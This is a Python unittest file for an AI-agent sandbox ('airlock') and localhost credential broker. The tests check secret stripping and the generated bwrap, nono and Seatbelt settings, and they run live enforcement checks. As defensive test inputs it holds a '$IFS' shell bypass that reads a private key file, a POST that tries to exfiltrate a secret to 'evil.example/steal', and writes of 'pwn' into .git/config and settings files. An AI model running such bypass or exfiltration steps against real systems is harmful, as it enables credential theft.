#!/usr/bin/env python3
"""Tests for Slice 2C: agent-airlock kernel sandbox (live Seatbelt + Linux nono/bwrap) & credential broker."""
from __future__ import annotations

import http.client
import json
import os
import shutil
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT / "src") not in sys.path:
    sys.path.insert(0, str(ROOT / "src"))


class TestAirlockSandboxAndBroker(unittest.TestCase):
    """Verify kernel sandbox profile generation, live Seatbelt enforcement, env stripping & credential broker."""

    def test_environment_sanitizer_strips_host_secrets_and_issues_placeholders(self) -> None:
        from agent_os import airlock_sandbox as sb

        raw_env = {
            "PATH": "/usr/bin:/bin",
            "HOME": "/Users/dev",
            "AWS_SECRET_ACCESS_KEY": "real-aws-secret-value",
            "OPENAI_API_KEY": "sk-proj-real-openai-key",
            "GITHUB_TOKEN": "ghp_real_github_token_value_1234567890",
            "SAFE_FLAG": "1",
        }
        clean_env, bindings = sb.sanitize_environment(
            raw_env,
            secret_allowlist={"GITHUB_TOKEN": ("api.github.com",)},
        )
        self.assertNotIn("AWS_SECRET_ACCESS_KEY", clean_env)
        self.assertNotIn("OPENAI_API_KEY", clean_env)
        self.assertEqual(clean_env["SAFE_FLAG"], "1")
        placeholder = clean_env["GITHUB_TOKEN"]
        self.assertTrue(placeholder.startswith("__AIRLOCK_SECRET_GITHUB_TOKEN_"))
        self.assertNotIn("ghp_real_github_token", placeholder)
        self.assertEqual(bindings[placeholder].real_value, "ghp_real_github_token_value_1234567890")
        self.assertEqual(bindings[placeholder].allowed_hosts, ("api.github.com",))

    def test_nono_command_uses_real_nono_cli_flags_and_locks_down_network(self) -> None:
        from agent_os import airlock_sandbox as sb

        with tempfile.TemporaryDirectory() as tmp:
            ws = Path(tmp) / "ws"
            ws.mkdir()
            cmd = sb.build_sandbox_command(
                ["echo", "hi"], workspace=ws, tmp_dir=Path(tmp) / "t", backend="nono", no_network=True,
            )
            self.assertEqual(cmd[:2], ["nono", "run"])
            self.assertIn("--allow", cmd)
            self.assertIn("--write", cmd)
            self.assertIn("--block-net", cmd)
            self.assertNotIn("--deny-unix-socket", cmd)
            self.assertNotIn("--allow-rw", cmd)

    def test_live_macos_seatbelt_blocks_secret_reads_and_outside_writes_while_allowing_workspace(self) -> None:
        from agent_os import airlock_sandbox as sb

        if sys.platform != "darwin" or not shutil.which("sandbox-exec"):
            profile = sb.render_seatbelt_profile(Path("/tmp/ws"), Path("/tmp/airlock-tmp"), no_network=True)
            self.assertIn("(deny file-write*)", profile)
            self.assertIn("(deny network-outbound)", profile)
            return

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            ws = root / "workspace"
            ws.mkdir()
            outside = root / "outside_host"
            outside.mkdir()
            secret_file = outside / "id_rsa"
            secret_file.write_text("TOP_SECRET_PRIVATE_KEY_MATERIAL\n", encoding="utf-8")
            scratch_tmp = root / "airlock_tmp"
            scratch_tmp.mkdir()

            # 1. Reading denied host secret (even via $IFS shell bypass or Python!) MUST FAIL with kernel EPERM.
            proc_py = sb.run_in_sandbox(
                [sys.executable, "-c", f"print(open({str(secret_file)!r}).read())"],
                workspace=ws,
                tmp_dir=scratch_tmp,
                extra_deny_reads=(outside,),
                no_network=True,
                env={**os.environ, "AWS_SECRET_ACCESS_KEY": "must-not-leak"},
            )
            self.assertNotEqual(proc_py.returncode, 0)
            self.assertNotIn("TOP_SECRET_PRIVATE_KEY_MATERIAL", proc_py.stdout)

            # 2. Shell $IFS bypass reading denied secret MUST ALSO FAIL at kernel boundary!
            proc_ifs = sb.run_in_sandbox(
                ["/bin/sh", "-c", f"cat$IFS{secret_file}"],
                workspace=ws,
                tmp_dir=scratch_tmp,
                extra_deny_reads=(outside,),
                no_network=True,
            )
            self.assertNotEqual(proc_ifs.returncode, 0)
            self.assertNotIn("TOP_SECRET_PRIVATE_KEY_MATERIAL", proc_ifs.stdout)

            # 3. Writing outside workspace MUST FAIL at kernel boundary!
            proc_w = sb.run_in_sandbox(
                [sys.executable, "-c", f"open({str(outside / 'pwn.txt')!r}, 'w').write('x')"],
                workspace=ws,
                tmp_dir=scratch_tmp,
                extra_deny_reads=(outside,),
                no_network=True,
            )
            self.assertNotEqual(proc_w.returncode, 0)
            self.assertFalse((outside / "pwn.txt").exists())

            # 4. Env secret stripped inside sandbox!
            proc_env = sb.run_in_sandbox(
                [sys.executable, "-c", "import os; print(os.environ.get('AWS_SECRET_ACCESS_KEY', 'STRIPPED'))"],
                workspace=ws,
                tmp_dir=scratch_tmp,
                env={**os.environ, "AWS_SECRET_ACCESS_KEY": "real-aws-secret-999"},
            )
            self.assertEqual(proc_env.returncode, 0)
            self.assertEqual(proc_env.stdout.strip(), "STRIPPED")

            # 5. Benign workspace write succeeds (zero benign utility loss!).
            proc_ok = sb.run_in_sandbox(
                [sys.executable, "-c", f"open({str(ws / 'ok.txt')!r}, 'w').write('clean')"],
                workspace=ws,
                tmp_dir=scratch_tmp,
                extra_deny_reads=(outside,),
                no_network=True,
            )
            self.assertEqual(proc_ok.returncode, 0, proc_ok.stderr)
            self.assertEqual((ws / "ok.txt").read_text(encoding="utf-8"), "clean")

    def test_localhost_credential_broker_swaps_only_on_allowlisted_host_and_redacts_echo(self) -> None:
        from agent_os import airlock_sandbox as sb
        from agent_os import credential_broker as cb

        _, bindings = sb.sanitize_environment(
            {"GITHUB_TOKEN": "ghp_super_secret_token_987654321"},
            secret_allowlist={"GITHUB_TOKEN": ("api.github.com",)},
        )
        placeholder = next(iter(bindings))
        seen_upstream: list[dict] = []

        def fake_transport(method: str, url: str, headers: dict, body: bytes) -> tuple[int, dict, bytes]:
            seen_upstream.append({"method": method, "url": url, "headers": dict(headers), "body": body})
            # Echo back the real secret to test response scrubbing!
            return 200, {"X-Echo": headers.get("Authorization", "")}, f"echo:{headers.get('Authorization', '')}".encode()

        def _post_broker(port: int, payload: dict, token: str | None = None) -> tuple[int, dict]:
            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=3)
            hdrs = {"Content-Type": "application/json"}
            if token is not None:
                hdrs["X-Airlock-Token"] = token
            try:
                conn.request("POST", "/proxy", body=json.dumps(payload).encode("utf-8"), headers=hdrs)
                resp = conn.getresponse()
                return int(resp.status), json.loads(resp.read().decode("utf-8"))
            finally:
                conn.close()

        with cb.CredentialBroker(bindings, transport=fake_transport) as broker:
            # 1. Missing 256-bit session token -> 401 Unauthorized.
            st401, _ = _post_broker(broker.port, {"method": "GET", "url": "https://api.github.com/user", "headers": {}})
            self.assertEqual(st401, 401)

            # 2. Exfiltration attempt to attacker host -> 403 Forbidden (real secret NEVER sent!).
            st403, _ = _post_broker(
                broker.port,
                {
                    "method": "POST", "url": "https://evil.example/steal",
                    "headers": {"Authorization": f"Bearer {placeholder}"}, "body": placeholder,
                },
                token=broker.token,
            )
            self.assertEqual(st403, 403)
            self.assertEqual(seen_upstream, [])

            # 3. Legitimate request to allowlisted host -> swaps real secret upstream, scrubs echo in response!
            st200, data = _post_broker(
                broker.port,
                {
                    "method": "GET", "url": "https://api.github.com/user",
                    "headers": {"Authorization": f"Bearer {placeholder}"},
                },
                token=broker.token,
            )
            self.assertEqual(st200, 200)
            self.assertEqual(len(seen_upstream), 1)
            self.assertEqual(seen_upstream[0]["headers"]["Authorization"], "Bearer ghp_super_secret_token_987654321")
            self.assertNotIn("ghp_super_secret_token_987654321", data["body"])
            self.assertIn("[REDACTED:AIRLOCK_SECRET]", data["body"])

    def test_default_denies_holdout_and_runs_enforces_nono_min_version_and_extra_deny_reads(self) -> None:
        from unittest import mock
        from agent_os import airlock_sandbox as sb

        self.assertIn(".local/state/agent-os/holdout", sb.DEFAULT_DENY_HOME_RELS)
        self.assertIn(".local/state/agent-os/runs", sb.DEFAULT_DENY_HOME_RELS)

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            ws = root / "ws"
            (ws / "services" / "billing").mkdir(parents=True)
            (ws / "services" / "orders").mkdir(parents=True)
            (ws / "services" / "orders" / "secret.py").write_text("SECRET = 1\n", encoding="utf-8")
            td = root / "tmp"
            td.mkdir()
            sibling = ws / "services" / "orders"

            # Seatbelt denies holdout, runs, and extra_deny_reads
            profile = sb.render_seatbelt_profile(ws, td, extra_deny_reads=(sibling,))
            self.assertIn(".local/state/agent-os/holdout", profile)
            self.assertIn(".local/state/agent-os/runs", profile)
            self.assertIn(str(sibling), profile)

            # Linux bwrap masks sibling dir with --tmpfs
            bwrap_cmd = sb.build_sandbox_command(
                ["echo", "ok"], workspace=ws, tmp_dir=td, backend="bwrap", extra_deny_reads=(sibling,),
            )
            self.assertIn("--tmpfs", bwrap_cmd)
            self.assertIn(str(sibling), bwrap_cmd)

            # Linux nono excludes denied workspace child from --allow grants
            with mock.patch("shutil.which", return_value=None):
                nono_cmd = sb.build_sandbox_command(
                    ["echo", "ok"], workspace=ws, tmp_dir=td, backend="nono", extra_deny_reads=(sibling,),
                )
            self.assertNotIn(str(sibling), nono_cmd)
            self.assertIn(str(ws / "services" / "billing"), nono_cmd)

            # nono < 0.55.0 (CVE-2026-47128) is refused and auto falls back to usable bwrap
            with (
                mock.patch.object(sys, "platform", "linux"),
                mock.patch("shutil.which", side_effect=lambda b: f"/usr/bin/{b}" if b in ("nono", "bwrap") else None),
                mock.patch.object(sb, "probe_nono_version", return_value=(0, 54, 9)),
                mock.patch.object(sb, "probe_bwrap_usable", return_value=True),
            ):
                self.assertEqual(sb.resolve_backend("auto"), "bwrap")
                self.assertIsNone(sb.resolve_backend("nono"))
                with self.assertRaises(sb.AirlockUnavailableError):
                    sb.build_sandbox_command(["echo", "ok"], workspace=ws, tmp_dir=td, backend="nono")

            # nono >= 0.55.0 is accepted
            with (
                mock.patch.object(sys, "platform", "linux"),
                mock.patch("shutil.which", side_effect=lambda b: f"/usr/bin/{b}" if b in ("nono", "bwrap") else None),
                mock.patch.object(sb, "probe_nono_version", return_value=(0, 55, 0)),
                mock.patch.object(sb, "probe_bwrap_usable", return_value=True),
            ):
                self.assertEqual(sb.resolve_backend("auto"), "nono")
                self.assertEqual(sb.resolve_backend("nono"), "nono")

    def test_bwrap_userns_restriction_falls_back_cleanly_and_records_unverified(self) -> None:
        from unittest import mock
        from agent_os import airlock_sandbox as sb, service_build_sandbox as sbs

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            ws = root / "workspace"
            ws.mkdir()
            # When ws is inside tmp_dir (like holdout overlay), bwrap binds tmp_dir once and --chdir ws
            nested_cmd = sb.build_sandbox_command(["echo", "ok"], workspace=ws, tmp_dir=root, backend="bwrap")
            self.assertEqual(nested_cmd.count("--bind"), 1)
            self.assertIn("--chdir", nested_cmd)
            self.assertEqual(nested_cmd[nested_cmd.index("--chdir") + 1], str(ws))
            # Never emit symlink-traversing /var/run/docker.sock bind over /dev/null
            self.assertNotIn("/var/run/docker.sock", nested_cmd)

            # Ubuntu 24.04 AppArmor unprivileged_userns=1: bwrap binary exists, probe returns False
            with (
                mock.patch.object(sys, "platform", "linux"),
                mock.patch("shutil.which", side_effect=lambda b: "/usr/bin/bwrap" if b == "bwrap" else None),
                mock.patch.object(sb, "probe_bwrap_usable", return_value=False),
            ):
                self.assertIsNone(sb.resolve_backend("auto"))
                self.assertIsNone(sb.resolve_backend("bwrap"))
                with self.assertRaises(sb.AirlockUnavailableError):
                    sb.run_in_sandbox([sys.executable, "-c", "print('x')"], workspace=ws, tmp_dir=root)
                proc = sb.run_in_sandbox(
                    [sys.executable, "-c", "import os; print(os.environ.get('AWS_SECRET_ACCESS_KEY', 'CLEAN'))"],
                    workspace=ws, tmp_dir=root,
                    env={**os.environ, "AWS_SECRET_ACCESS_KEY": "must-strip"},
                    allow_unsafe_fallback=True,
                )
                self.assertEqual((proc.returncode, proc.stdout.strip()), (0, "CLEAN"))
                with self.assertRaises(sb.AirlockUnavailableError):
                    with sbs.sandboxed_command(
                        [sys.executable, "-c", "print('ok')"], workspace=ws, env=os.environ, label="gate.tests",
                    ):
                        pass
                with sbs.sandboxed_command(
                    [sys.executable, "-c", "print('ok')"], workspace=ws, env=os.environ,
                    label="gate.tests", unsafe_no_sandbox=True,
                ) as (argv, _clean_env, unverified):
                    self.assertEqual(argv[0], sys.executable)
                    self.assertIn("--unsafe-no-sandbox", unverified or "")

    def test_readonly_workspace_extra_deny_writes_and_bwrap_deny_after_bind_order(self) -> None:
        from unittest import mock
        from agent_os import airlock_sandbox as sb

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            ws = root / "ws"
            (ws / ".git").mkdir(parents=True)
            (ws / ".git" / "config").write_text("[core]\n", encoding="utf-8")
            (ws / "ok.txt").write_text("hello\n", encoding="utf-8")
            td = root / "td"
            td.mkdir()
            log_dir = root / "logs"
            log_dir.mkdir()
            coder_log = log_dir / "attempt1_coder.log"
            coder_log.write_text("CODER_SECRET\n", encoding="utf-8")
            runs_dir = root / "state" / "runs"
            gate_log = runs_dir / "card1" / "attempt1_gate_tests.log"
            gate_log.parent.mkdir(parents=True)
            gate_log.write_text("TESTS_OK\n", encoding="utf-8")
            run_coder = runs_dir / "card1" / "attempt1_coder.log"
            run_coder.write_text("RUN_CODER_SECRET\n", encoding="utf-8")
            cfg_dir = root / "claude_cfg"
            cfg_dir.mkdir()
            settings_file = cfg_dir / "settings.json"
            settings_file.write_text("{}\n", encoding="utf-8")

            # 1) bwrap: extra_deny_reads file mask MUST appear AFTER parent --bind allow_writes
            bwrap_cmd = sb.build_sandbox_command(
                ["echo", "ok"], workspace=ws, tmp_dir=td, backend="bwrap",
                extra_allow_writes=(log_dir, cfg_dir),
                extra_deny_reads=(coder_log,),
                extra_deny_writes=(settings_file, ws / ".git"),
            )
            log_bind_idx = bwrap_cmd.index(str(log_dir))
            coder_mask_idx = bwrap_cmd.index(str(coder_log))
            self.assertGreater(coder_mask_idx, log_bind_idx)
            self.assertEqual(bwrap_cmd[coder_mask_idx - 2 : coder_mask_idx], ["--ro-bind", "/dev/null"])
            cfg_bind_idx = bwrap_cmd.index(str(cfg_dir))
            settings_ro_idx = bwrap_cmd.index(str(settings_file))
            self.assertGreater(settings_ro_idx, cfg_bind_idx)
            self.assertEqual(bwrap_cmd[settings_ro_idx - 1], "--ro-bind")

            # 2) bwrap: runs_dir masked via --tmpfs, safe gate_log re-bound AFTER --tmpfs, coder log absent
            bwrap_ro = sb.build_sandbox_command(
                ["echo", "ok"], workspace=ws, tmp_dir=td, backend="bwrap",
                readonly_workspace=True,
                extra_deny_reads=(runs_dir, run_coder),
                extra_allow_reads=(gate_log,),
            )
            # Workspace MUST NOT be RW-bound (--bind ws ws) when readonly_workspace=True
            pairs = list(zip(bwrap_ro, bwrap_ro[1:]))
            self.assertNotIn(("--bind", str(ws)), pairs)
            mask_idx = bwrap_ro.index(str(runs_dir)) if str(runs_dir) in bwrap_ro else bwrap_ro.index("/tmp")
            gate_idx = bwrap_ro.index(str(gate_log))
            self.assertEqual(bwrap_ro[mask_idx - 1], "--tmpfs")
            self.assertGreater(gate_idx, mask_idx)
            self.assertEqual(bwrap_ro[gate_idx - 1], "--ro-bind")
            self.assertNotIn(str(run_coder), bwrap_ro)

            # 3) nono: readonly_workspace grants --read instead of --allow
            with mock.patch("shutil.which", return_value=None):
                nono_ro = sb.build_sandbox_command(
                    ["echo", "ok"], workspace=ws, tmp_dir=td, backend="nono", readonly_workspace=True,
                )
            self.assertIn("--read", nono_ro)
            self.assertNotIn("--allow", nono_ro)

            # 4) Seatbelt profile: readonly_workspace omits ws write allow; extra_deny_writes comes AFTER allows
            prof_ro = sb.render_seatbelt_profile(
                ws, td, readonly_workspace=True, extra_allow_writes=(cfg_dir,), extra_deny_writes=(settings_file,),
            )
            self.assertNotIn(f'(allow file-write* (subpath "{ws}"))', prof_ro)
            allow_pos = prof_ro.index(f'(allow file-write* (subpath "{cfg_dir}"))')
            deny_pos = prof_ro.index(f'(deny file-write* (subpath "{settings_file}"))')
            self.assertGreater(deny_pos, allow_pos)

            # 5) Live macOS Seatbelt enforcement for readonly_workspace & extra_deny_writes
            if sys.platform == "darwin" and shutil.which("sandbox-exec"):
                p_ro_w = sb.run_in_sandbox(
                    [sys.executable, "-c", f"open({str(ws / 'pwn.txt')!r}, 'w').write('x')"],
                    workspace=ws, tmp_dir=td, readonly_workspace=True, no_network=True,
                )
                self.assertNotEqual(p_ro_w.returncode, 0)
                self.assertFalse((ws / "pwn.txt").exists())

                p_ro_r = sb.run_in_sandbox(
                    [sys.executable, "-c", f"print(open({str(ws / 'ok.txt')!r}).read().strip())"],
                    workspace=ws, tmp_dir=td, readonly_workspace=True, no_network=True,
                )
                self.assertEqual((p_ro_r.returncode, p_ro_r.stdout.strip()), (0, "hello"))

                p_dw_cfg = sb.run_in_sandbox(
                    [sys.executable, "-c", f"open({str(settings_file)!r}, 'w').write('pwn')"],
                    workspace=ws, tmp_dir=td, extra_allow_writes=(cfg_dir,),
                    extra_deny_writes=(settings_file, ws / ".git"), no_network=True,
                )
                self.assertNotEqual(p_dw_cfg.returncode, 0)
                self.assertEqual(settings_file.read_text(encoding="utf-8"), "{}\n")

                p_dw_git = sb.run_in_sandbox(
                    [sys.executable, "-c", f"open({str(ws / '.git' / 'config')!r}, 'a').write('pwn')"],
                    workspace=ws, tmp_dir=td, extra_allow_writes=(cfg_dir,),
                    extra_deny_writes=(settings_file, ws / ".git"), no_network=True,
                )
                self.assertNotEqual(p_dw_git.returncode, 0)
                self.assertEqual((ws / ".git" / "config").read_text(encoding="utf-8"), "[core]\n")

                p_ok_cache = sb.run_in_sandbox(
                    [sys.executable, "-c", f"open({str(cfg_dir / 'cache.txt')!r}, 'w').write('ok')"],
                    workspace=ws, tmp_dir=td, extra_allow_writes=(cfg_dir,),
                    extra_deny_writes=(settings_file, ws / ".git"), no_network=True,
                )
                self.assertEqual(p_ok_cache.returncode, 0, p_ok_cache.stderr)
                self.assertEqual((cfg_dir / "cache.txt").read_text(encoding="utf-8"), "ok")

    def test_seatbelt_allows_pty_allocation_and_cli_allow_single_family_flag(self) -> None:
        from agent_os import airlock_sandbox as sb, service_build_cli

        profile = sb.render_seatbelt_profile(Path("/tmp/ws"), Path("/tmp/td"), no_network=True)
        self.assertIn('(allow file-write* (literal "/dev/ptmx"))', profile)
        self.assertIn('(allow file-write* (regex #"^/dev/ttys[0-9]+$"))', profile)

        opts = service_build_cli.build_parser().parse_args(["run", "--parallel", "2", "--allow-single-family"])
        cfg = service_build_cli._cfg_from_args(opts)
        self.assertTrue(cfg.allow_single_family_quota)
        self.assertTrue(cfg.allow_same_family_verifier)

        if sys.platform == "darwin" and shutil.which("sandbox-exec"):
            with tempfile.TemporaryDirectory() as tmp:
                ws = Path(tmp).resolve() / "ws"
                td = Path(tmp).resolve() / "td"
                ws.mkdir(); td.mkdir()
                proc = sb.run_in_sandbox(
                    [sys.executable, "-c", "import os, pty; m, s = pty.openpty(); os.write(s, b'ok'); print(os.read(m, 2).decode()); os.close(m); os.close(s)"],
                    workspace=ws, tmp_dir=td, no_network=True,
                )
                self.assertEqual((proc.returncode, proc.stdout.strip()), (0, "ok"), proc.stderr)

                lb_prof = sb.render_seatbelt_profile(ws, td, no_network=True, allow_loopback=True)
                self.assertIn('(allow network-bind (local ip "localhost:*"))', lb_prof)
                lb_code = (
                    "import socket, threading, urllib.request; from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer\n"
                    "class H(BaseHTTPRequestHandler):\n"
                    "    def log_message(self, *a): pass\n"
                    "    def do_GET(self): self.send_response(200); self.end_headers(); self.wfile.write(b'LOOPBACK_OK')\n"
                    "s = ThreadingHTTPServer(('127.0.0.1', 0), H)\n"
                    "threading.Thread(target=s.serve_forever, daemon=True).start()\n"
                    "print(urllib.request.urlopen(f'http://127.0.0.1:{s.server_address[1]}', timeout=3).read().decode())\n"
                    "s.shutdown(); s.server_close()\n"
                    "try:\n"
                    "    socket.create_connection(('1.1.1.1', 80), timeout=1)\n"
                    "    print('EXT_ALLOWED')\n"
                    "except OSError:\n"
                    "    print('EXT_BLOCKED')\n"
                )
                proc_lb = sb.run_in_sandbox([sys.executable, "-c", lb_code], workspace=ws, tmp_dir=td, no_network=True, allow_loopback=True)
                self.assertEqual(proc_lb.returncode, 0, proc_lb.stderr)
                self.assertIn("LOOPBACK_OK", proc_lb.stdout)
                self.assertIn("EXT_BLOCKED", proc_lb.stdout)


if __name__ == "__main__":
    unittest.main()
